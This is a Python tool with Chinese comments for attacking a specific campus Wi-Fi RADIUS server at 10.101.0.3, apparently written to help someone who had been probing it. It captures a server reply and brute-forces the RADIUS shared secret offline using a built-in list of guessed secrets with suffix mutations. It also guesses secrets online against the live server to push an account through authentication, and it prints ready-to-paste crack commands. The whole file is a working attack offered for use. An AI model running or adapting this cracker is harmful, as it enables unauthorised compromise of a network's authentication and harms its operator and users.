#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""radius_pap.py —— 把 RADIUS 那条真正打通，并纠正「11 种密码形态」这个方向错误。

━━━ 先说清楚为什么那 11 种形态必然全失败 ━━━

RFC 2865 规定，Access-Request 里的 User-Password(Attr-2) **不是密码本身**，是：

    P1 = password[0:16]  XOR  MD5(secret + Request-Authenticator)
    P2 = password[16:32] XOR  MD5(secret + P1)
    ...（每 16 字节链接一次）

也就是说，服务端拿到 Attr-2 之后，是**用共享密钥 secret 去解密**的。
你把密码 MD5 一下再塞进去，服务端解开得到的是「MD5串的原文」，
跟真实密码对不上 —— 不管换几种哈希，全是 auth fail。这不是密码的问题，是 secret 的问题。

你那份总结里最关键的一句话其实已经指向答案了：
「请求 secret 校验：不校验 —— 任何 secret 的包都收，都回包」

这句话有两层意思：
  ① 服务器不校验 Request-Authenticator（RFC 要求的那个校验），所以你随便填都收
  ② 但服务器**依然要用真 secret 去解 User-Password** —— 所以真正的卡点是 secret 未知

━━━ 本脚本的两条路 ━━━

路线 A（在线，慢但直接）：用猜的 secret 加密真实明文密码，发 Access-Request，
        看错误信息有没有从 GI102 变成别的。命中就是 Accept 或者文案变了。

路线 B（离线，快，这是关键）：Response-Authenticator 的算法是
        MD5(Code + ID + Length + Request-Authenticator + Attributes + secret)
        这里面除了 secret 你**全都有**（回包原始字节你自己就收到了）。
        所以：抓一个回包 → 拿字典离线跑 → 几十万条/秒，不受任何限速。
        这是把「secret 未知」变成「secret 可离线爆破」的那一步，你上一轮没做。

用法：
  # 路线 B：先抓一个回包，然后离线爆（推荐先做这个，不产生流量压力）
  python3 radius_pap.py capture --host 10.101.0.3 --user 账号 --pwd 密码 -o resp.bin
  python3 radius_pap.py crack --resp resp.bin --reqauth <hex> --dict secrets.txt
  python3 radius_pap.py crack --resp resp.bin --reqauth <hex> --builtin

  # 路线 A：在线试 secret + 正确密码
  python3 radius_pap.py online --host 10.101.0.3 --user 账号 --pwd 密码

  # 验证一个具体 secret
  python3 radius_pap.py online --host 10.101.0.3 --user 账号 --pwd 密码 --secret giwifi

  # 只用 CHAP（不依赖 secret 加密，用来判断云端认不认 CHAP）
  python3 radius_pap.py chap --host 10.101.0.3 --user 账号 --pwd 密码

纯标准库：socket + hashlib + struct。
"""

import argparse
import binascii
import hashlib
import json
import os
import socket
import struct
import sys
import time

# ---------------- 属性编号 ----------------
A_USER_NAME = 1
A_USER_PASSWORD = 2
A_CHAP_PASSWORD = 3
A_NAS_IP = 4
A_NAS_PORT = 5
A_FRAMED_IP = 8
A_REPLY_MESSAGE = 18
A_STATE = 24
A_ACCT_SESSION_ID = 44
A_CHAP_CHALLENGE = 60

CODE = {1: "Access-Request", 2: "Access-Accept", 3: "Access-Reject",
        4: "Accounting-Request", 5: "Accounting-Response",
        11: "Access-Challenge"}


def hr(t=""):
    print("-" * 78 if not t else "-- %s %s" % (t, "-" * max(0, 74 - len(t))))


def say(tag, msg):
    print("%s %s" % (tag, msg))
    sys.stdout.flush()


# ---------------- 编码 ----------------
def enc_attr(t, v):
    if isinstance(v, str):
        v = v.encode()
    if isinstance(v, int):
        v = struct.pack("!I", v)
    return bytes([t, len(v) + 2]) + v


def enc_secret_pwd(password, secret, reqauth):
    """RFC 2865 §5.2：User-Password 链接加密。"""
    p = password.encode() if isinstance(password, str) else password
    if len(p) > 128:
        p = p[:128]
    if len(p) % 16:
        p += b"\x00" * (16 - len(p) % 16)
    out = b""
    prev = reqauth
    for i in range(0, len(p), 16):
        h = hashlib.md5(secret + prev).digest()
        blk = bytes(a ^ b for a, b in zip(p[i:i + 16], h))
        out += blk
        prev = blk
    return out


def enc_chap(password, ident, challenge):
    """CHAP-Password = ident(1) + MD5(ident + password + challenge)"""
    p = password.encode() if isinstance(password, str) else password
    return bytes([ident]) + hashlib.md5(bytes([ident]) + p + challenge).digest()


def build_request(ident, attrs, reqauth=None):
    reqauth = reqauth or os.urandom(16)
    body = b"".join(attrs)
    length = 20 + len(body)
    pkt = bytes([1, ident]) + struct.pack("!H", length) + reqauth + body
    return pkt, reqauth


# ---------------- 解析 ----------------
def parse_packet(data):
    if len(data) < 20:
        return None
    code, ident, length = struct.unpack("!BBH", data[:4])
    auth = data[4:20]
    attrs = []
    i = 20
    while i + 2 <= min(length, len(data)):
        t = data[i]
        ln = data[i + 1]
        if ln < 2 or i + ln > len(data):
            break
        attrs.append((t, data[i + 2:i + ln]))
        i += ln
    return {"code": code, "code_name": CODE.get(code, str(code)),
            "ident": ident, "length": length, "auth": auth,
            "attrs": attrs, "raw": data[:length]}


def reply_msg(pkt):
    for t, v in pkt["attrs"]:
        if t == A_REPLY_MESSAGE:
            return v.decode("utf-8", "replace")
    return ""


def verify_response_auth(pkt, reqauth, secret):
    """MD5(Code+ID+Length+RequestAuth+Attributes+secret)"""
    code = bytes([pkt["code"]])
    ident = bytes([pkt["ident"]])
    length = struct.pack("!H", pkt["length"])
    attrs = b"".join(bytes([t, len(v) + 2]) + v for t, v in pkt["attrs"])
    calc = hashlib.md5(code + ident + length + reqauth + attrs + secret).digest()
    return calc == pkt["auth"]


def send_recv(host, port, pkt, timeout=4, retries=3):
    last = None
    for _ in range(retries):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(timeout)
        try:
            s.sendto(pkt, (host, port))
            data, _ = s.recvfrom(4096)
            return data
        except socket.timeout:
            last = "timeout"
            continue
        except Exception as e:
            last = str(e)
            continue
        finally:
            s.close()
    return last


# ---------------- 内置 secret 字典 ----------------
BUILTIN_SECRETS = [
    "testing123", "secret", "radius", "radiussecret", "shared", "sharedsecret",
    "giwifi", "GiWiFi", "GIWIFI", "giwifi123", "giwifi@123", "giwifi_secret",
    "sdjsxy", "SDJSXY", "sdjsxy123", "sdjsxy@123", "sdjsxy_secret",
    "gportal", "gportal123", "gportal@123", "portal", "portal123",
    "123456", "12345678", "123456789", "111111", "000000", "666666", "888888",
    "admin", "admin123", "root", "password", "passw0rd", "P@ssw0rd",
    "10.101.0.3", "1010103", "huawei", "Huawei@123", "netengine",
    "radius123", "radius@123", "radiusd", "freeradius", "eap", "mysecret",
    "key", "authkey", "acctkey", "nas", "nas123", "bras", "bras123",
]


def load_dict(path):
    out = []
    if path and os.path.exists(path):
        for line in open(path, "r", errors="ignore"):
            line = line.strip()
            if line and not line.startswith("#"):
                out.append(line)
    return out


# ---------------- 路线 B：离线爆破 ----------------
def cmd_crack(a):
    raw = open(a.resp, "rb").read()
    pkt = parse_packet(raw)
    if not pkt:
        say("[-]", "回包太短，不是有效 RADIUS 包")
        return
    reqauth = binascii.unhexlify(a.reqauth.replace(" ", ""))
    say("[*]", "回包：%s  长度=%d  Reply=%r"
        % (pkt["code_name"], pkt["length"], reply_msg(pkt)))
    if len(pkt["auth"]) != 16:
        say("[-]", "Authenticator 不是 16 字节，这个包不能用")
        return

    words = list(BUILTIN_SECRETS) if a.builtin or not a.dict else []
    words += load_dict(a.dict)
    if a.secret:
        words = [a.secret]

    # 常见变形：原词 + 常见后缀
    if a.mutate:
        extra = []
        for w in list(words)[:400]:
            for suf in ("1", "123", "!", "@123", "2024", "2025", "2026", "#", "888"):
                extra.append(w + suf)
        words += extra

    seen = set()
    n = 0
    t0 = time.time()
    for w in words:
        if w in seen:
            continue
        seen.add(w)
        n += 1
        if verify_response_auth(pkt, reqauth, w.encode()):
            print()
            say("[+]", "★ 命中！shared secret = %r" % w)
            say("[*]", "试了 %d 个，用时 %.1fs" % (n, time.time() - t0))
            say("[*]", "下一步：python3 radius_pap.py online --host %s --user 账号 --pwd 密码 --secret %r"
                % (a.host or "<host>", w))
            return
    print()
    say("[-]", "没命中（试了 %d 个，%.1fs）" % (n, time.time() - t0))
    say("[.]", "三种可能：")
    say("[.]", "  ① secret 不在字典里 → 扩大字典（rockyou 前 10 万条 + 学校名变形）")
    say("[.]", "  ② 这个 RADIUS 是自研的，Response-Authenticator 没按 RFC 算 → 离线这条路废，只能在线")
    say("[.]", "  ③ 回包是 Access-Challenge，链条还没走完 → 把 --raw-hex 拿出来单独看")
    if a.raw_hex:
        print()
        say("[*]", "回包原文 hex：")
        print(binascii.hexlify(pkt["raw"]).decode())
        print()
        say("[*]", "Request-Authenticator hex：")
        print(binascii.hexlify(reqauth).decode())


# ---------------- 路线 A：在线 ----------------
def make_attrs(a, secret, reqauth):
    """按你实测推进到的字段集构造：User-Name + Framed-IP + Acct-Session-Id + User-Password"""
    attrs = [enc_attr(A_USER_NAME, a.user)]
    if a.nas_ip:
        attrs.append(enc_attr(A_NAS_IP, socket.inet_aton(a.nas_ip)))
    if a.sta_ip:
        attrs.append(enc_attr(A_FRAMED_IP, socket.inet_aton(a.sta_ip)))
    if a.session_id:
        attrs.append(enc_attr(A_ACCT_SESSION_ID, a.session_id))
    if a.nas_port:
        attrs.append(enc_attr(A_NAS_PORT, int(a.nas_port)))
    attrs.append(enc_attr(A_USER_PASSWORD, enc_secret_pwd(a.pwd, secret, reqauth)))
    return attrs


def cmd_online(a):
    secrets = [a.secret] if a.secret else (BUILTIN_SECRETS + load_dict(a.dict))
    ident = 1
    base_info = {"GI99": "缺字段", "GI102": "auth fail（→ 到了密码比对这一层）",
                 "GI130": "user auth info is empty"}
    seen_msgs = {}
    print("\n== 在线试 secret（用真实明文密码，按 RFC 加密）==")
    say("[*]", "用户=%s  密码长度=%d  间隔=%.1fs" % (a.user, len(a.pwd), a.delay))
    for i, sec in enumerate(secrets):
        reqauth = os.urandom(16)
        attrs = make_attrs(a, sec.encode(), reqauth)
        pkt, reqauth = build_request(ident, attrs, reqauth)
        ident = ident % 255 + 1
        data = send_recv(a.host, a.port, pkt, timeout=a.timeout)
        if isinstance(data, str):
            print("  [%3d] %-22r → %s" % (i, sec, data))
            continue
        p = parse_packet(data)
        msg = reply_msg(p) if p else ""
        key = msg.strip() or p["code_name"]
        seen_msgs[key] = seen_msgs.get(key, 0) + 1

        if p and p["code"] == 2:
            print()
            say("[+]", "★★ Accept！shared secret = %r" % sec)
            say("[+]", "这条认证链路能用 secret=%r 直接把账号送上线" % sec)
            print(json.dumps({"secret": sec, "code": p["code_name"],
                              "reply": msg}, ensure_ascii=False, indent=2))
            return
        if p and p["code"] == 11:
            print()
            say("[+]", "Access-Challenge（要接着走状态机）secret=%r" % sec)
            print(json.dumps({"secret": sec, "challenge": True,
                              "attrs": [(t, binascii.hexlify(v).decode())
                                        for t, v in p["attrs"]]}, indent=2))
            return
        if msg not in base_info:
            say("[?]", "文案变化 → %-22r  %r" % (sec, msg))
            if verify_response_auth(p, reqauth, sec.encode()):
                say("[+]", "并且 Response-Auth 校验通过 → secret 确认是 %r" % sec)
            else:
                say("[.]", "但 Response-Auth 校验没过（可能不是 RFC 实现）")
        else:
            print("  [%3d] %-22r → %s %s" % (i, sec, p["code_name"] if p else "?", msg[:60]))
        if a.delay:
            time.sleep(a.delay)

    print()
    hr("在线结果汇总")
    for k, v in sorted(seen_msgs.items(), key=lambda x: -x[1]):
        print("  %-46s ×%d" % (k[:46], v))
    if len(seen_msgs) == 1:
        say("[.]", "所有 secret 的返回完全一致 → 说明返回值不随 secret 变。")
        say("[.]", "这不代表 secret 无关，而是「解错了也报同一句」。此时离线爆（crack）才是正路。")


# ---------------- CHAP ----------------
def cmd_chap(a):
    print("\n== CHAP 路径（不依赖 secret 加密密码）==")
    say("[*]", "CHAP-Password 是客户端自己算的 MD5(ident+pwd+challenge)，所以这条不猜 secret")
    say("[*]", "你上一轮 both 模式已经走到 GI102，说明结构对、值不对。这里做两个对照。")
    ident = 1
    for mode in ("both", "attr60"):
        challenge = os.urandom(16)
        attrs = [enc_attr(A_USER_NAME, a.user),
                 enc_attr(A_ACCT_SESSION_ID, a.session_id or "1")]
        if a.sta_ip:
            attrs.append(enc_attr(A_FRAMED_IP, socket.inet_aton(a.sta_ip)))
        cid = int(time.time()) % 255
        attrs.append(enc_attr(A_CHAP_PASSWORD, enc_chap(a.pwd, cid, challenge)))
        if mode in ("both", "attr60"):
            attrs.append(enc_attr(A_CHAP_CHALLENGE, challenge))
        pkt, reqauth = build_request(ident, attrs)
        ident = ident % 255 + 1
        data = send_recv(a.host, a.port, pkt, timeout=a.timeout)
        if isinstance(data, str):
            print("  %-8s → %s" % (mode, data))
            continue
        p = parse_packet(data)
        print("  %-8s → %s  %r" % (mode, p["code_name"] if p else "?", reply_msg(p) if p else ""))
        if a.delay:
            time.sleep(a.delay)
    print()
    say("[.]", "判读：如果两种都是 GI102，说明 CHAP 结构被接受、值不对。")
    say("[.]", "两件事会同时导致它：①服务器把 CHAP 转给云端，云端只认 PAP ②challenge 被服务端替换")
    say("[.]", "→ 所以 PAP + 正确 secret 才是主线，CHAP 只是旁证。")


# ---------------- capture ----------------
def cmd_capture(a):
    """发一个请求，把回包原始字节存下来，供离线爆破用。"""
    reqauth = os.urandom(16)
    attrs = make_attrs(a, (a.secret or "testing123").encode(), reqauth)
    pkt, reqauth = build_request(1, attrs, reqauth)
    data = send_recv(a.host, a.port, pkt, timeout=a.timeout)
    if isinstance(data, str):
        say("[-]", "没收到回包：%s" % data)
        return
    out = a.out or "resp.bin"
    open(out, "wb").write(data)
    p = parse_packet(data)
    say("[+]", "回包已存：%s（%d B）" % (out, len(data)))
    say("[*]", "Code=%s  Reply=%r" % (p["code_name"], reply_msg(p)))
    print()
    hr("离线爆破命令（复制粘贴即可）")
    print("  python3 radius_pap.py crack --resp %s \\" % out)
    print("      --reqauth %s --builtin --mutate" % binascii.hexlify(reqauth).decode())
    print()
    say("[*]", "这两个值已写进 %s.reqauth.txt，别弄丢 —— 它是离线爆破的另一半钥匙" % out)
    open(out + ".reqauth.txt", "w").write(binascii.hexlify(reqauth).decode() + "\n")


# ---------------- main ----------------
def add_common(p):
    p.add_argument("--host", default="10.101.0.3")
    p.add_argument("--port", type=int, default=1812)
    p.add_argument("--user", default="")
    p.add_argument("--pwd", default="")
    p.add_argument("--secret", default="")
    p.add_argument("--session-id", default="1")
    p.add_argument("--sta-ip", default="")
    p.add_argument("--nas-ip", default="")
    p.add_argument("--nas-port", default="")
    p.add_argument("--timeout", type=float, default=4.0)
    p.add_argument("--dict", default="")
    p.add_argument("--delay", type=float, default=1.0)


def main():
    ap = argparse.ArgumentParser(description="RADIUS PAP/CHAP + shared secret 离线爆破")
    sub = ap.add_subparsers(dest="cmd")

    p1 = sub.add_parser("crack", help="离线爆 shared secret（推荐先做）")
    p1.add_argument("--resp", required=True, help="抓到的回包 .bin")
    p1.add_argument("--reqauth", required=True, help="请求的 authenticator hex")
    p1.add_argument("--dict", default="")
    p1.add_argument("--secret", default="")
    p1.add_argument("--builtin", action="store_true")
    p1.add_argument("--mutate", action="store_true", help="加常见后缀变形")
    p1.add_argument("--raw-hex", action="store_true")
    p1.add_argument("--host", default="")

    p2 = sub.add_parser("online", help="在线试 secret + 正确密码")
    add_common(p2)

    p3 = sub.add_parser("chap", help="CHAP 对照")
    add_common(p3)

    p4 = sub.add_parser("capture", help="抓一个回包供离线爆破")
    add_common(p4)
    p4.add_argument("-o", "--out", default="resp.bin")

    a = ap.parse_args()
    if a.cmd == "crack":
        cmd_crack(a)
    elif a.cmd == "online":
        if not (a.user and a.pwd):
            ap.error("online 需要 --user 和 --pwd")
        cmd_online(a)
    elif a.cmd == "chap":
        if not (a.user and a.pwd):
            ap.error("chap 需要 --user 和 --pwd")
        cmd_chap(a)
    elif a.cmd == "capture":
        if not (a.user and a.pwd):
            ap.error("capture 需要 --user 和 --pwd")
        cmd_capture(a)
    else:
        ap.print_help()


if __name__ == "__main__":
    main()
